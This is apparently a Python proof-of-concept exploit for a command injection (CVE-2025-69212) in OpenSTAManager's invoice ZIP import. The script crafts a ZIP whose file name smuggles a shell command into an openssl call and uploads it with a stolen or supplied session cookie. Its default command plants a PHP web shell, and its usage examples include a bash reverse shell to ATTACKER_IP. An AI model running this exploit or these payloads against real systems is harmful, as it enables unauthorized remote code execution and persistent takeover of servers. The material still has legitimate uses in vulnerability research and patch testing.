#!/usr/bin/env python3
"""
CVE-2025-69212 POC - OpenSTAManager Command Injection
Exploits: https://github.com/lukasz-rybak/CVE-2025-69212

The vulnerability is in src/Util/XML.php:100
- decodeP7M() passes unsanitized filenames to exec()
- Attacker can upload ZIP with malicious .p7m filename
- When extracted, the filename gets injected into openssl command
- Result: Remote Code Execution as web server user

Requirements:
  - Authenticated access to invoice import functionality
  - Target running OpenSTAManager <= 2.9.8
"""

import zipfile
import requests
import sys
import argparse
from io import BytesIO

def create_exploit_zip(command):
    """
    Create a malicious ZIP file that executes a command.
    
    The payload works because PHP's ZipArchive splits filenames on '/'
    so we can inject semicolons in the filename itself.
    
    Vulnerability: 
      exec('openssl smime -verify ... -in "'.$file.'" ...', ...)
    
    Attack:
      Filename: invoice.p7m";[CMD];echo ".p7m
      Result:   exec('openssl ... -in "invoice.p7m";[CMD];echo ".p7m" ...')
    
    This closes the quotes, injects our command, and opens quotes again.
    """
    
    # Command to execute - must NOT contain / because ZipArchive splits on it
    # Use relative paths or cd first
    malicious_filename = f'invoice.p7m";{command};echo ".p7m'
    
    # Create ZIP in memory
    zip_buffer = BytesIO()
    with zipfile.ZipFile(zip_buffer, 'w') as zf:
        # Write dummy P7M content (doesn't matter, command runs before parsing)
        zf.writestr(malicious_filename, b"DUMMY_P7M_CONTENT")
    
    zip_buffer.seek(0)
    return zip_buffer.getvalue()

def exploit(target_url, session_cookie, command):
    """
    Upload malicious ZIP and trigger the exploit.
    
    Target endpoints:
    - /actions.php?id_plugin=48&id_module=14 (importFE_ZIP plugin)
    
    The application will:
    1. Extract ZIP file
    2. Iterate over files
    3. Find .p7m files
    4. Call decodeP7M() with malicious filename
    5. Command executes before XML parsing fails
    """
    
    # Create exploit ZIP
    zip_data = create_exploit_zip(command)
    
    # Prepare request
    url = f"{target_url}/actions.php"
    cookies = {'PHPSESSID': session_cookie}
    
    files = {
        'blob1': ('exploit.zip', BytesIO(zip_data), 'application/zip')
    }
    
    data = {
        'op': 'save',
        'id_module': '14',
        'id_plugin': '48'
    }
    
    print("[*] Uploading malicious ZIP...")
    print(f"[*] Target: {url}")
    print(f"[*] Command: {command}")
    
    try:
        response = requests.post(url, files=files, data=data, cookies=cookies, timeout=10)
        print(f"[*] Status Code: {response.status_code}")
        
        # 500 error is EXPECTED - XML parsing fails AFTER command execution
        if response.status_code == 500:
            print("[+] Got 500 error (expected - command likely executed)")
            print("[+] Check if shell.php exists at /files/SHELL.php")
            return True
        elif response.status_code == 200:
            print("[+] Got 200 OK")
            return True
        else:
            print(f"[-] Unexpected status code: {response.status_code}")
            print(response.text[:500])
            return False
            
    except Exception as e:
        print(f"[-] Error: {e}")
        return False

def main():
    parser = argparse.ArgumentParser(
        description='CVE-2025-69212 OpenSTAManager RCE POC',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Create webshell
  python3 cve_2025_69212_poc.py -u http://localhost:8081 -c PHPSESSID123 \\
    -cmd "cd files && echo '<?php system(\$_GET[\"c\"]); ?>' > shell.php"

  # Execute command
  python3 cve_2025_69212_poc.py -u http://localhost:8081 -c PHPSESSID123 \\
    -cmd "cd files && id > output.txt"

  # Reverse shell
  python3 cve_2025_69212_poc.py -u http://localhost:8081 -c PHPSESSID123 \\
    -cmd "cd files && bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"
        """
    )
    
    parser.add_argument('-u', '--url', required=True, help='Target URL (e.g., http://localhost:8081)')
    parser.add_argument('-c', '--cookie', required=True, help='PHPSESSID cookie value')
    parser.add_argument('-cmd', '--command', default='cd files && echo "<?php system($_GET[\"c\"]); ?>" > shell.php',
                        help='Command to execute')
    
    args = parser.parse_args()
    
    print("""
╔═══════════════════════════════════════════════════════════════╗
║       CVE-2025-69212 - OpenSTAManager RCE POC                 ║
║   OpenSTAManager <= 2.9.8 - Command Injection in P7M Handler  ║
╚═══════════════════════════════════════════════════════════════╝
    """)
    
    # Validate inputs
    if not args.url.startswith('http'):
        print("[-] URL must start with http:// or https://")
        sys.exit(1)
    
    if len(args.cookie) < 10:
        print("[-] Cookie seems too short")
        sys.exit(1)
    
    # Run exploit
    success = exploit(args.url, args.cookie, args.command)
    
    if success:
        print("\n[+] Exploit completed!")
        print("[*] If shell creation was the command, access: /files/shell.php?c=id")
    else:
        print("\n[-] Exploit may have failed")
        sys.exit(1)

if __name__ == '__main__':
    main()
